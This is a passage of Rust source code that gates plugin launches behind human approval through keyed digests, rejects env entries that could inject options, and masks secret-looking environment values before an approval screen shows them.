//! KT-2355 — the launch of a plugin a human approved, on KT-2212's model: an
//! approved launch runs, one nobody approved runs nowhere (no probe, no file),
//! and nothing falls back to running it unapproved.
//!
//! A config's launch is its command, its effective arguments, every env key,
//! and the value of each key its catalogue entry does not declare: a value
//! under a declared key is a credential the launch reads, not part of it,
//! except in a config synced to the owner's CLI files, where it picks whose
//! account the owner's own terminal acts as. The catalogue's own launch (its
//! server as shipped, no other arguments, declared keys only) needs no
//! approval unless it is synced there with a credential.

use std::collections::{BTreeMap, BTreeSet, HashMap};
use std::sync::OnceLock;

use crate::models::{ApiAuthKind, HostSyncMode, McpServer, McpTransport, MASKED_VALUE};

/// The mark of a config stored before KT-2355: startup seals it into the
/// digest of the launch it holds; until then it approves nothing.
pub const GRANDFATHERED: &str = "grandfathered";

/// A catalogue entry's stdio launch and the keys whose values are credentials.
/// A sync records the binary's on the server row, so the next release judges
/// a launch « under the old row » against what Kronn shipped then.
#[derive(Debug, Clone, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub struct Shipped {
    pub stdio: Option<(String, Vec<String>)>,
    pub declared: BTreeSet<String>,
}

fn catalogue() -> &'static HashMap<String, Shipped> {
    static CATALOGUE: OnceLock<HashMap<String, Shipped>> = OnceLock::new();
    CATALOGUE.get_or_init(|| {
        crate::core::registry::builtin_registry()
            .into_iter()
            .map(|definition| {
                let mut declared: BTreeSet<String> = definition.env_keys.into_iter().collect();
                if let Some(spec) = &definition.api_spec {
                    declared.extend(spec.config_keys.iter().map(|key| key.env_key.clone()));
                    if let ApiAuthKind::CliToken {
                        fallback_env_key: Some(fallback),
                        ..
                    } = &spec.auth
                    {
                        declared.insert(fallback.clone());
                    }
                }
                let stdio = match definition.transport {
                    McpTransport::Stdio { command, args } => Some((command, args)),
                    _ => None,
                };
                (definition.id, Shipped { stdio, declared })
            })
            .collect()
    })
}

/// This binary's catalogue entry `server_id`.
pub fn shipped(server_id: &str) -> Option<&'static Shipped> {
    catalogue().get(server_id)
}

/// True when the catalogue entry `server_id` declares `key`: its value is a
/// credential the launch reads, not part of it.
pub fn is_declared(server_id: &str, key: &str) -> bool {
    shipped(server_id).is_some_and(|shipped| shipped.declared.contains(key))
}

/// True when `server` started with these arguments and keys is the launch
/// `shipped` describes.
fn is_catalogue(
    shipped: Option<&Shipped>,
    server: &McpServer,
    args_override: Option<&Vec<String>>,
    env_keys: &[String],
) -> bool {
    let (Some(shipped), McpTransport::Stdio { command, args }) = (shipped, &server.transport)
    else {
        return false;
    };
    let Some((shipped_command, shipped_args)) = &shipped.stdio else {
        return false;
    };
    command == shipped_command
        && args == shipped_args
        && args_override.is_none_or(|own| own == shipped_args)
        && env_keys.iter().all(|key| shipped.declared.contains(key))
}

/// True when a sync writes the config to the owner's CLI files: there its
/// declared values are part of the launch.
pub fn host_synced(mode: &HostSyncMode) -> bool {
    matches!(mode, HostSyncMode::GlobalOnly | HostSyncMode::MirrorAll)
}

/// True when the launch starts a local program only a human may approve: a
/// stdio launch other than the catalogue's own, or one `synced` to the CLI
/// files with a credential. Judged from `env_keys` alone: only
/// [`needs_approval_of`] calls it, with the keys of an env it read.
fn needs_approval(
    shipped: Option<&Shipped>,
    server: &McpServer,
    args_override: Option<&Vec<String>>,
    env_keys: &[String],
    synced: bool,
) -> bool {
    matches!(server.transport, McpTransport::Stdio { .. })
        && ((synced && !env_keys.is_empty())
            || !is_catalogue(shipped, server, args_override, env_keys))
}

/// What a stdio launch runs, canonical: `None` for a launch that starts no
/// program. Equal identities are the same launch. Never stored or shown: only
/// its keyed digest is.
pub fn launch_identity(
    server: &McpServer,
    args_override: Option<&Vec<String>>,
    env: &HashMap<String, String>,
    synced: bool,
) -> Option<String> {
    identity_under(shipped(&server.id), server, args_override, env, synced)
}

fn identity_under(
    shipped: Option<&Shipped>,
    server: &McpServer,
    args_override: Option<&Vec<String>>,
    env: &HashMap<String, String>,
    synced: bool,
) -> Option<String> {
    let McpTransport::Stdio { command, args } = &server.transport else {
        return None;
    };
    let declared = shipped.map(|shipped| &shipped.declared);
    let env: BTreeMap<&str, Option<&str>> = env
        .iter()
        .map(|(key, value)| {
            let credential = declared.is_some_and(|keys| keys.contains(key));
            (
                key.as_str(),
                (synced || !credential).then_some(value.as_str()),
            )
        })
        .collect();
    Some(serde_json::json!([command, args_override.unwrap_or(args), env]).to_string())
}

/// The keyed digest of [`launch_identity`]: what an approval names, readable by
/// no one without the instance key. Empty when the key cannot be read.
pub fn launch_digest(
    server: &McpServer,
    args_override: Option<&Vec<String>>,
    env: &HashMap<String, String>,
    secret: &str,
    synced: bool,
) -> Option<String> {
    digest_under(
        shipped(&server.id),
        server,
        args_override,
        env,
        secret,
        synced,
    )
}

/// [`launch_digest`] with the declared keys of `shipped`.
pub(crate) fn digest_under(
    shipped: Option<&Shipped>,
    server: &McpServer,
    args_override: Option<&Vec<String>>,
    env: &HashMap<String, String>,
    secret: &str,
    synced: bool,
) -> Option<String> {
    identity_under(shipped, server, args_override, env, synced).map(|identity| {
        crate::core::crypto::secret_keyed_digest(
            secret,
            b"kronn-plugin-launch",
            identity.as_bytes(),
        )
    })
}

/// [`needs_approval`] judged from the env itself: an env whose keys are not the
/// `env_keys` column's, or one that could not be read (`None`), is never the
/// catalogue's launch.
pub fn needs_approval_of(
    server: &McpServer,
    args_override: Option<&Vec<String>>,
    env_keys: &[String],
    env: Option<&HashMap<String, String>>,
    synced: bool,
) -> bool {
    needs_approval_under(
        shipped(&server.id),
        server,
        args_override,
        env_keys,
        env,
        synced,
    )
}

fn needs_approval_under(
    shipped: Option<&Shipped>,
    server: &McpServer,
    args_override: Option<&Vec<String>>,
    env_keys: &[String],
    env: Option<&HashMap<String, String>>,
    synced: bool,
) -> bool {
    let Some(env) = env else {
        return matches!(server.transport, McpTransport::Stdio { .. });
    };
    let listed: BTreeSet<&str> = env_keys.iter().map(String::as_str).collect();
    let held: BTreeSet<&str> = env.keys().map(String::as_str).collect();
    let keys: Vec<String> = env.keys().cloned().collect();
    matches!(server.transport, McpTransport::Stdio { .. })
        && (listed != held || needs_approval(shipped, server, args_override, &keys, synced))
}

/// The one judge of whether a config's launch may start or reach a file, asked
/// by the probe, test-all, every CLI-file writer and Claude's whitelist: true
/// when `mark` approves it or it is the catalogue's own. `env` is the env read
/// from the row (`None`: unreadable, never approved); the `env_keys` column
/// never decides alone, and an env no launch may carry is never approved.
pub fn approved(
    server: &McpServer,
    args_override: Option<&Vec<String>>,
    env_keys: &[String],
    env: Option<&HashMap<String, String>>,
    mark: Option<&str>,
    secret: &str,
    synced: bool,
) -> bool {
    let launch = Launch {
        server,
        args_override,
        env_keys,
        env,
        synced,
    };
    approved_under(shipped(&server.id), &launch, mark, secret)
}

/// A config's launch as the judge reads it.
pub struct Launch<'a> {
    pub server: &'a McpServer,
    pub args_override: Option<&'a Vec<String>>,
    pub env_keys: &'a [String],
    pub env: Option<&'a HashMap<String, String>>,
    pub synced: bool,
}

/// [`approved`] against the catalogue entry `shipped` rather than this
/// binary's: a catalogue update judges a launch under the row it replaces.
pub(crate) fn approved_under(
    shipped: Option<&Shipped>,
    launch: &Launch<'_>,
    mark: Option<&str>,
    secret: &str,
) -> bool {
    let Launch {
        server,
        args_override,
        env_keys,
        env,
        synced,
    } = *launch;
    if env.is_some_and(|env| check_env(env).is_err()) {
        return false;
    }
    if !needs_approval_under(shipped, server, args_override, env_keys, env, synced) {
        return true;
    }
    let (Some(env), Some(mark)) = (env, mark) else {
        return false;
    };
    digest_under(shipped, server, args_override, env, secret, synced)
        .is_some_and(|digest| !digest.is_empty() && digest == mark)
}

/// An env entry no launch may carry: a name that is empty or holds `=` or a
/// NUL byte, or a value that holds a NUL byte. bwrap reads the env from a
/// NUL-separated stream, where a NUL would start an option of its own.
pub fn env_entry_invalid(name: &[u8], value: &[u8]) -> bool {
    name.is_empty() || name.contains(&0) || name.contains(&b'=') || value.contains(&0)
}

/// A plugin env refused before it is stored (`plugin_env_invalid`). Names the
/// key as [`shown_env_name`] shows it, escaped, never a value: a value may be
/// a credential, and so may a name holding `=` (a pasted `TOKEN=value`).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct EnvInvalid {
    pub key: String,
}

impl EnvInvalid {
    fn named(key: &str) -> Self {
        Self {
            key: shown_env_name(key),
        }
    }
}

impl std::fmt::Display for EnvInvalid {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(
            f,
            "the plugin environment variable `{}` cannot be stored: a name must not be empty \
             or hold `=` or a NUL byte, and a value must not hold a NUL byte",
            self.key.escape_debug()
        )
    }
}

impl std::error::Error for EnvInvalid {}

/// The first entry of `env` no launch may carry, in key order.
pub fn check_env(env: &HashMap<String, String>) -> Result<(), EnvInvalid> {
    let mut keys: Vec<&String> = env.keys().collect();
    keys.sort();
    match keys
        .into_iter()
        .find(|key| env_entry_invalid(key.as_bytes(), env[*key].as_bytes()))
    {
        Some(key) => Err(EnvInvalid::named(key)),
        None => Ok(()),
    }
}

/// The entry no launch may carry, read from `env` when it could be decrypted,
/// from the `names` a config lists otherwise: names are stored readable.
pub fn invalid_entry(
    env: Option<&HashMap<String, String>>,
    names: &[String],
) -> Option<EnvInvalid> {
    match env {
        Some(env) => check_env(env).err(),
        None => names
            .iter()
            .find(|name| env_entry_invalid(name.as_bytes(), b""))
            .map(|key| EnvInvalid::named(key)),
    }
}

// ─── An approval's view of the env ───────────────────────────────────────────

/// The keys, besides every one ending in `PATH`, `DIRS` or `DIRECTORIES`
/// (`XDG_CONFIG_DIRS`), whose value is a list of paths or modules a loader
/// reads entry by entry.
const PATH_LISTS: &[&str] = &[
    "KUBECONFIG",
    "SSL_CERT_DIR",
    "PHP_INI_SCAN_DIR",
    "LD_PRELOAD",
    "LD_AUDIT",
    "DYLD_INSERT_LIBRARIES",
    "RUBYLIB",
    "PERL5LIB",
    "PERLLIB",
    "ERL_LIBS",
    "DOTNET_STARTUP_HOOKS",
    "GTK_MODULES",
    "GIO_EXTRA_MODULES",
    "R_LIBS",
    "R_LIBS_USER",
    "R_LIBS_SITE",
];

/// The JVM's option variables: the JVM never reads a word as the value of the
/// word before it.
const JVM_OPTIONS: &[&str] = &["JAVA_TOOL_OPTIONS", "JDK_JAVA_OPTIONS", "_JAVA_OPTIONS"];

/// The variables a launch script hands `java` among its options: Maven expands
/// them unquoted, so each whitespace starts a word the JVM reads alone.
const JVM_LAUNCH_OPTIONS: &[&str] = &["JAVA_OPTS", "MAVEN_OPTS", "GRADLE_OPTS", "CATALINA_OPTS"];

/// How the program a variable steers splits its value into words: a shell
/// ([`words`], a word may name the next as getopt reads it), Node
/// ([`node_words`]), the JVM (`'…'` and `"…"`), or whitespace alone (Ruby,
/// Perl, a script expanding `$MAVEN_OPTS` unquoted), where a bare word is read
/// as the switches given (`ruby`, `perl`) or as anything (`None`: the class
/// `java` runs).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Reading {
    Shell,
    Node,
    Jvm,
    Plain(Option<&'static str>),
}

/// How `upper`'s value is split. Only a shell's reading names across words:
/// Node, Ruby, Perl and the JVM read every word as an option of its own.
fn reading(upper: &str) -> Reading {
    match upper {
        "NODE_OPTIONS" => Reading::Node,
        "RUBYOPT" => Reading::Plain(Some("dEIKrTUvwW")),
        "PERL5OPT" => Reading::Plain(Some("CDIMTUWdmtw")),
        _ if JVM_OPTIONS.contains(&upper) => Reading::Jvm,
        _ if JVM_LAUNCH_OPTIONS.contains(&upper) => Reading::Plain(None),
        _ => Reading::Shell,
    }
}

/// Past these, a value is masked whole: each word or entry costs a pass of the
/// redactor.
const REVIEWED_VALUE_MAX: usize = 4096;
const REVIEWED_WORDS_MAX: usize = 256;
const REVIEWED_LIST_MAX: usize = 65536;
const REVIEWED_ENTRIES_MAX: usize = 1024;

/// Past this many cells, what a rewrite without a mark changed is not diffed:
/// the value is masked whole.
const DIFF_CELLS_MAX: usize = 1 << 20;

/// What the naming rule puts after a word: a value every reader of a named
/// secret hides (`--api-key x1:y2`, `-u x1:y2`), which no pattern hides alone.
/// A bare `x` is too short for the reader of `--api-key`.
const NAMED_PROBE: &str = "x1:y2";

/// The mark `redact_stored_text` leaves where it hid a value.
const REDACTED: &str = "***REDACTED***";

/// A key's name that reads like a secret's but holds a path: shown.
const NAMED_PATHS: &[&str] = &["PWD", "OLDPWD", "GOOGLE_APPLICATION_CREDENTIALS"];

/// Last segments that name where a value is or what runs (`GIT_ASKPASS`,
/// `DATABASE_URL`, `SOPS_AGE_KEY_CMD`): a secret's name ending so is no
/// secret.
const LOCATION: &[&str] = &[
    "ASKPASS",
    "COMMAND",
    "CMD",
    "PROVIDER",
    "URI",
    "PATH",
    "HOME",
    "URL",
    "HOST",
    "FILE",
    "SOCK",
    "DIR",
    "DIRECTORY",
    "FOLDER",
];

/// Of [`LOCATION`], the ones whose value is a path.
const PATH_LOCATION: &[&str] = &["PATH", "HOME", "FILE", "SOCK", "DIR", "DIRECTORY", "FOLDER"];

/// Whether the name of an env key says its value is a secret: one of its
/// segments (split at `_`, at a lower-to-upper case change and where an
/// acronym meets a word) names one, unless the last names a location
/// ([`LOCATION`]). In `GIT_CONFIG_KEY_<n>`, `KEY` is a git setting's name.
pub fn names_a_secret_key(key: &str) -> bool {
    secret_name_end(key).is_some_and(|last| !LOCATION.contains(&last.as_str()))
}

/// Whether an approval hides the value of `key` whole: its name names a
/// secret, or a secret's path (`GITHUB_TOKEN_FILE`) holding no path.
/// A command (`RESTIC_PASSWORD_COMMAND`) stays shown: it steers the launch.
pub fn hides_env_value(key: &str, value: &str) -> bool {
    match secret_name_end(key) {
        None => false,
        Some(last) if PATH_LOCATION.contains(&last.as_str()) => !looks_like_a_path(value),
        Some(last) => !LOCATION.contains(&last.as_str()),
    }
}

/// The last segment of `key` when one of its segments names a secret.
fn secret_name_end(key: &str) -> Option<String> {
    const WHOLE: &[&str] = &[
        "KEY", "KEYS", "KEK", "PASS", "PWD", "PW", "AUTH", "SESSION", "CREDS", "PAT", "JWT", "OTP",
        "TOTP", "HOTP", "PSK", "SEED", "SALT", "HMAC", "PRIVATE",
    ];
    // A pin is a code (`PIN_CODE`, `APP_PIN`) unless it pins a version.
    const PINNED: &[&str] = &["VERSION", "VERSIONS", "DEPENDENCIES", "DEPS"];
    const INSIDE: &[&str] = &[
        "TOKEN",
        "SECRET",
        "PASSWORD",
        "PASSWD",
        "PASSPHRASE",
        "PASSCODE",
        "APIKEY",
        "ACCESSKEY",
        "SECRETKEY",
        "PRIVKEY",
        "PRIVATEKEY",
        "AUTHKEY",
        "SSHPASS",
        "PGPASS",
        "CREDENTIAL",
        "COOKIE",
        "AUTHORIZATION",
        "BEARER",
        "MNEMONIC",
    ];
    if NAMED_PATHS
        .iter()
        .any(|path| key.eq_ignore_ascii_case(path))
    {
        return None;
    }
    let segments = name_segments(key);
    let git_setting = key.to_ascii_uppercase().starts_with("GIT_CONFIG_");
    let last = segments.last().cloned().unwrap_or_default();
    segments
        .iter()
        .enumerate()
        .any(|(at, segment)| {
            (WHOLE.contains(&segment.as_str()) && !(git_setting && segment == "KEY"))
                || INSIDE.iter().any(|word| segment.contains(word))
                || (segment == "PIN"
                    && !segments
                        .get(at + 1)
                        .is_some_and(|next| PINNED.contains(&next.as_str())))
        })
        .then_some(last)
}

fn name_segments(key: &str) -> Vec<String> {
    let chars: Vec<char> = key.chars().collect();
    let mut segments = vec![String::new()];
    for (at, &c) in chars.iter().enumerate() {
        if !c.is_ascii_alphanumeric() {
            segments.push(String::new());
            continue;
        }
        let before = at.checked_sub(1).map(|before| chars[before]);
        let after_lower = before.is_some_and(|b| b.is_ascii_lowercase() || b.is_ascii_digit());
        // `SSHKey`: the acronym ends where a capitalised word starts.
        let acronym_end = before.is_some_and(|b| b.is_ascii_uppercase())
            && chars.get(at + 1).is_some_and(|n| n.is_ascii_lowercase());
        if c.is_ascii_uppercase() && (after_lower || acronym_end) {
            segments.push(String::new());
        }
        segments
            .last_mut()
            .expect("one segment at least")
            .push(c.to_ascii_uppercase());
    }
    segments.retain(|segment| !segment.is_empty());
    segments
}

/// A value read as a path: absolute, a UNC path or named pipe (`\\.\pipe\x`),
/// relative, a drive, or a home (`~`, `~user/`) or variable (`$HOME/`,
/// `${HOME}`, `%APPDATA%\`) that ends there or at a separator.
fn looks_like_a_path(value: &str) -> bool {
    let bytes = value.as_bytes();
    // Where a part ends: the value's end or a separator.
    let part_end = |at: usize| matches!(bytes.get(at), None | Some(b'/' | b'\\'));
    // The end of a name from `from`: capitals for a POSIX variable (`$ecretPw9`
    // is none), any case for a Windows one.
    let name = |from: usize, capitals: bool| {
        let fits = |byte: &u8| {
            let letter = if capitals {
                byte.is_ascii_uppercase()
            } else {
                byte.is_ascii_alphabetic()
            };
            letter || byte.is_ascii_digit() || *byte == b'_'
        };
        let len = bytes
            .get(from..)?
            .iter()
            .take_while(|byte| fits(byte))
            .count();
        (len > 0 && !bytes[from].is_ascii_digit()).then_some(from + len)
    };
    let closed = |end: Option<usize>, close: u8| {
        end.is_some_and(|end| bytes.get(end) == Some(&close) && part_end(end + 1))
    };
    let home_or_variable = match bytes.first() {
        Some(b'$') if bytes.get(1) == Some(&b'{') => closed(name(2, true), b'}'),
        Some(b'$') => name(1, true).is_some_and(part_end),
        Some(b'%') => closed(name(1, false), b'%'),
        Some(b'~') => {
            let user = bytes[1..]
                .iter()
                .take_while(|byte| {
                    byte.is_ascii_alphanumeric() || matches!(byte, b'.' | b'_' | b'-')
                })
                .count();
            // `~` and `~/x` and `~bob/x`; a bare `~Secret9` is no path.
            match bytes.get(1 + user) {
                None => user == 0,
                Some(b'/' | b'\\') => true,
                _ => false,
            }
        }
        _ => false,
    };
    value.is_empty()
        || home_or_variable
        || ["/", "\\\\", "./", "../"]
            .iter()
            .any(|start| value.starts_with(start))
        || (bytes.len() >= 3
            && bytes[0].is_ascii_alphabetic()
            && bytes[1] == b':'
            && matches!(bytes[2], b'\\' | b'/'))
}

/// `value` of `key` as an approval shows it, and whether anything in it was
/// masked. Every character the whole-value pass (`redact_stored_text`) hides
/// is masked, then each word's rules add to it ([`words_mask`]). A list of
/// paths reads entry by entry ([`list_mask`]), and an option variable word by
/// word as its runtime splits it ([`reading`]), neither naming across them.
pub fn shown_env_value(key: &str, value: &str) -> (String, bool) {
    let chars: Vec<char> = value.chars().collect();
    let upper = key.to_ascii_uppercase();
    let list = ["PATH", "DIRS", "DIRECTORIES"]
        .iter()
        .any(|end| upper.ends_with(end));
    let mask = if list || PATH_LISTS.contains(&upper.as_str()) {
        list_mask(value, &chars)
    } else {
        words_mask(value, &chars, reading(&upper))
    };
    match mask {
        Some(mask) => (render(&chars, &mask), mask.contains(&true)),
        None => (MASKED_VALUE.to_owned(), true),
    }
}

/// A name no launch may carry as every message shows it: the part before its
/// first `=`, shown as a value's word is, then `=…`.
pub fn shown_env_name(name: &str) -> String {
    match name.split_once('=') {
        Some((head, _)) => format!("{}=…", shown_word(head)),
        None => shown_word(name),
    }
}

/// A stored env name as any reader but its owner's edit lists it: one no
/// launch may carry cut by [`shown_env_name`], any other as it is.
pub fn listed_env_name(name: &str) -> String {
    if env_entry_invalid(name.as_bytes(), b"") {
        shown_env_name(name)
    } else {
        name.to_owned()
    }
}

/// One word as an approval shows it, read alone.
pub(crate) fn shown_word(word: &str) -> String {
    let chars: Vec<char> = word.chars().collect();
    let mut mask = hidden(word);
    mask_userinfo(&chars, &mut mask);
    mask_opaque_runs(&chars, &mut mask);
    render(&chars, &mask)
}

/// Which characters of `value` the whole-value pass hides. What it drops of
/// a URL without a mark is read here ([`url_secrets`]): the userinfo whole,
/// and of the query only the values, unless what stands before it is hidden.
fn hidden(value: &str) -> Vec<bool> {
    let chars: Vec<char> = value.chars().collect();
    let urls = url_secrets(&chars);
    let mut mask = vec![false; chars.len()];
    for (userinfo, tail) in &urls {
        mask[userinfo.clone()].fill(true);
        mask[tail.clone()].fill(true);
    }
    let read: Vec<usize> = (0..chars.len()).filter(|&at| !mask[at]).collect();
    let marks = redacted(&read.iter().map(|&at| chars[at]).collect::<String>());
    for (&at, hide) in read.iter().zip(marks) {
        mask[at] = hide;
    }
    for (_, tail) in urls {
        if !mask[tail.start - 1] {
            mask[tail.clone()].fill(false);
            mask_query_values(&chars, tail, &mut mask);
        }
    }
    mask
}

/// What the redactor hides of `value`: the literal text between its marks
/// placed back in order, else what a rewrite without a mark changed.
fn redacted(value: &str) -> Vec<bool> {
    let chars: Vec<char> = value.chars().collect();
    let whole = crate::core::redact::redact_stored_text(value);
    if whole == value {
        return vec![false; chars.len()];
    }
    let pieces: Vec<Vec<char>> = whole
        .split(REDACTED)
        .map(|piece| piece.chars().collect())
        .collect();
    aligned(&chars, &pieces).unwrap_or_else(|| {
        let kept: Vec<char> = whole.replace(REDACTED, "\0").chars().collect();
        diffed(&chars, &kept)
    })
}

/// Each piece placed after the one before it, at least one character apart:
/// a mark always stands for something hidden.
fn aligned(value: &[char], pieces: &[Vec<char>]) -> Option<Vec<bool>> {
    let (first, last) = (pieces.first()?, pieces.last()?);
    if !value.starts_with(first) {
        return None;
    }
    let mut hidden = vec![true; value.len()];
    hidden[..first.len()].fill(false);
    if pieces.len() == 1 {
        return (first.len() == value.len()).then_some(hidden);
    }
    if !value.ends_with(last) {
        return None;
    }
    let last_start = value.len() - last.len();
    let mut end = first.len();
    for piece in &pieces[1..pieces.len() - 1] {
        let from = end + 1;
        let at = (from..=last_start.saturating_sub(piece.len()))
            .find(|&at| value[at..at + piece.len()] == piece[..])?;
        hidden[at..at + piece.len()].fill(false);
        end = at + piece.len();
    }
    if last_start < end + 1 {
        return None;
    }
    hidden[last_start..].fill(false);
    Some(hidden)
}

/// What a rewrite without a mark changed (`ghp_…` written `gh*_…`): between
/// the common ends, cut at a blank, what a longest common subsequence with
/// `kept`, read from the start, leaves out, widened to each run of letters,
/// digits, `-` and `_` it touches. Past [`DIFF_CELLS_MAX`] cells between the
/// ends, or when a word is left with two masked parts (a piece would show
/// between them, `https:\/\/h\/?x=…` as JSON escapes it), all of `value` is
/// hidden.
fn diffed(value: &[char], kept: &[char]) -> Vec<bool> {
    let len = value.len();
    let same = |(one, other): &(&char, &char)| one == other;
    let common = value.iter().zip(kept).take_while(same).count();
    let prefix = value[..common]
        .iter()
        .rposition(|c| c.is_whitespace())
        .map_or(0, |at| at + 1);
    let common = value[prefix..]
        .iter()
        .rev()
        .zip(kept[prefix..].iter().rev())
        .take_while(same)
        .count();
    let suffix = value[len - common..]
        .iter()
        .position(|c| c.is_whitespace())
        .map_or(0, |at| common - at);
    let (middle, other) = (
        &value[prefix..len - suffix],
        &kept[prefix..kept.len() - suffix],
    );
    let (n, m) = (middle.len(), other.len());
    if n.saturating_mul(m) > DIFF_CELLS_MAX {
        return vec![true; len];
    }
    let mut lengths = vec![0u32; (n + 1) * (m + 1)];
    let cell = |i: usize, j: usize| i * (m + 1) + j;
    for i in (0..n).rev() {
        for j in (0..m).rev() {
            lengths[cell(i, j)] = if middle[i] == other[j] {
                lengths[cell(i + 1, j + 1)] + 1
            } else {
                lengths[cell(i + 1, j)].max(lengths[cell(i, j + 1)])
            };
        }
    }
    let mut hidden = vec![false; len];
    hidden[prefix..prefix + n].fill(true);
    let (mut i, mut j) = (0, 0);
    while i < n && j < m {
        if middle[i] == other[j] && lengths[cell(i, j)] == lengths[cell(i + 1, j + 1)] + 1 {
            hidden[prefix + i] = false;
            j += 1;
        } else if lengths[cell(i + 1, j)] < lengths[cell(i, j + 1)] {
            j += 1;
            continue;
        }
        i += 1;
    }
    let run = |c: &char| c.is_alphanumeric() || matches!(c, '_' | '-');
    let mut at = 0;
    while at < len {
        let start = at;
        while at < len && run(&value[at]) {
            at += 1;
        }
        if hidden[start..at].contains(&true) {
            hidden[start..at].fill(true);
        }
        at = at.max(start + 1);
    }
    let (mut parts, mut before) = (0, false);
    for (at, c) in value.iter().enumerate() {
        parts = if c.is_whitespace() {
            0
        } else {
            parts + usize::from(hidden[at] && !before)
        };
        before = hidden[at] && !c.is_whitespace();
        if parts > 1 {
            return vec![true; len];
        }
    }
    hidden
}

/// Each `http(s)://` URL as the whole-value pass finds it (up to a blank, a
/// quote, `<`, `>`, a backtick or `\`): its userinfo through its last `@`,
/// and its query and a fragment holding `=` or `&`, which the pass drops.
fn url_secrets(chars: &[char]) -> Vec<(std::ops::Range<usize>, std::ops::Range<usize>)> {
    let (mut found, mut at) = (Vec::new(), 0);
    while at < chars.len() {
        let head: String = chars[at..chars.len().min(at + 8)].iter().collect();
        let head = head.to_ascii_lowercase();
        let from = ["https://", "http://"]
            .iter()
            .find(|scheme| head.starts_with(*scheme))
            .map(|scheme| at + scheme.len())
            .filter(|_| {
                at == 0 || !(chars[at - 1].is_ascii_alphanumeric() || chars[at - 1] == '_')
            });
        let Some(from) = from else {
            at += 1;
            continue;
        };
        let end = (from..chars.len())
            .find(|&end| {
                c_space(chars[end]) || matches!(chars[end], '"' | '\'' | '<' | '>' | '`' | '\\')
            })
            .unwrap_or(chars.len());
        if end > from {
            let host = (from..end)
                .find(|&at| matches!(chars[at], '/' | '?' | '#'))
                .unwrap_or(end);
            let userinfo = (from..host)
                .rev()
                .find(|&at| chars[at] == '@')
                .map_or(from..from, |sign| from..sign + 1);
            let fragment = (host..end).find(|&at| chars[at] == '#').unwrap_or(end);
            let query = (host..fragment)
                .find(|&at| chars[at] == '?')
                .unwrap_or(fragment);
            let open = chars[fragment..end].iter().any(|c| matches!(c, '=' | '&'));
            found.push((userinfo, query..if open { end } else { fragment }));
        }
        at = end.max(at + 1);
    }
    found
}

/// A query's values masked, its separators and names shown (`?team=••••••`):
/// no `&` or `;` a shell runs sits inside a mask. A part that is no
/// `name=value` is masked whole.
fn mask_query_values(chars: &[char], tail: std::ops::Range<usize>, mask: &mut [bool]) {
    let mut start = tail.start;
    for at in tail.start..=tail.end {
        if at < tail.end && !matches!(chars[at], '?' | '#' | '&' | ';') {
            continue;
        }
        let part = &chars[start..at];
        let name = part
            .iter()
            .position(|&c| c == '=')
            .filter(|&eq| a_name(&part[..eq]) && part.get(eq + 1).is_some_and(|&c| c != '='));
        mask[name.map_or(start, |eq| start + eq + 1)..at].fill(true);
        start = at + 1;
    }
}

/// A query parameter's or an assignment's name (`api-version`, `a[]`): shown,
/// and what follows its `=` a value.
fn a_name(name: &[char]) -> bool {
    (1..=64).contains(&name.len())
        && (name[0].is_ascii_alphabetic() || name[0] == '_')
        && name
            .iter()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.' | '[' | ']'))
}

/// The mask of a value read word by word, `None` when it is too long to read.
/// After a word that names a secret ([`names_a_secret`], through a lone `=`
/// or `:` and an auth scheme) the next word is masked whole: an option too
/// when getopt reads it as the value, after an option that takes one. A word
/// masked as a value names nothing. An option with hidden characters keeps its
/// name up to `=` or `:` (or its short form), the rest masked, and is masked
/// whole when its first character is hidden. `-D<name>` carries its value
/// glued and names nothing ([`context_mask`]). Where a name that takes no
/// word after it (`token:`, `-D<name>`) hides the next word getopt reads
/// alone, the two readings disagree: the value is masked whole. Off a
/// shell's reading (an option variable a runtime splits itself), each word is
/// read alone, and a name masks only a bare word the runtime never runs: Node
/// and the JVM refuse one (but the launcher's `@argfile`), Ruby and Perl a
/// switch they do not take there. Where a shell reads the value, a mask never
/// hides what it runs, nor stands in a value it cannot read ([`shell_read`]).
fn words_mask(value: &str, chars: &[char], reading: Reading) -> Option<Vec<bool>> {
    if value.len() > REVIEWED_VALUE_MAX {
        return None;
    }
    let shell = shell_read(chars);
    let (words, blank): (_, fn(char) -> bool) = match reading {
        Reading::Shell => (shell.words.clone(), shell_blank),
        Reading::Node => (node_words(chars), |c| c == ' '),
        Reading::Jvm => (quoted_words(chars, &['\'', '"'], c_space), c_space),
        Reading::Plain(None) => (quoted_words(chars, &[], shell_blank), shell_blank),
        Reading::Plain(Some(_)) => (quoted_words(chars, &[], c_space), c_space),
    };
    if words.len() > REVIEWED_WORDS_MAX {
        return None;
    }
    // A script honouring quotes (`gradlew`, `catalina.sh`) reads a quoted span
    // as one word where `mvn` reads several: one holding a secret masks it all.
    if reading == Reading::Plain(None)
        && shell.words.iter().any(|&(start, stop)| {
            let span = &chars[start..stop];
            span.iter().any(|&c| blank(c))
                && hidden(&span.iter().collect::<String>()).contains(&true)
        })
    {
        return None;
    }
    let naming = reading == Reading::Shell;
    let bare_runs = |c: char| match reading {
        Reading::Plain(switches) => switches.is_none_or(|switches| switches.contains(c)),
        // The java launcher expands an `@argfile` (`JDK_JAVA_OPTIONS`).
        Reading::Jvm => c == '@',
        Reading::Shell | Reading::Node => false,
    };
    let (mut mask, alone) = if naming {
        context_mask(value, chars, &words)
    } else {
        let mut mask = vec![false; chars.len()];
        for &(start, stop) in &words {
            let word: String = chars[start..stop].iter().collect();
            for (at, hide) in hidden(&word).into_iter().enumerate() {
                mask[start + at] |= hide;
            }
        }
        (mask, None)
    };
    let (mut named, mut awaits, mut after_define, mut unsure) = (false, false, false, false);
    for &(start, stop) in &words {
        let word: String = chars[start..stop].iter().collect();
        let passes = (named || after_define) && passes_the_naming_on(&word);
        let lead = lead_of(chars, start, stop);
        let option = chars[lead] == '-';
        let define = defines(chars, (start, stop));
        // A `-D<name>` keeps its own reading: blanked, it would hide nothing.
        if let Some(alone) = alone
            .as_ref()
            .filter(|_| after_define && option && !define && !passes)
        {
            mask[start..stop].copy_from_slice(&alone[start..stop]);
        }
        let mut value_word = false;
        if passes {
        } else if named && (awaits || !option) && (naming || (!option && !bare_runs(chars[lead]))) {
            mask[start..stop].fill(true);
            value_word = true;
        } else {
            unsure |= naming && mask[lead] && (if option { !awaits } else { after_define });
            if option {
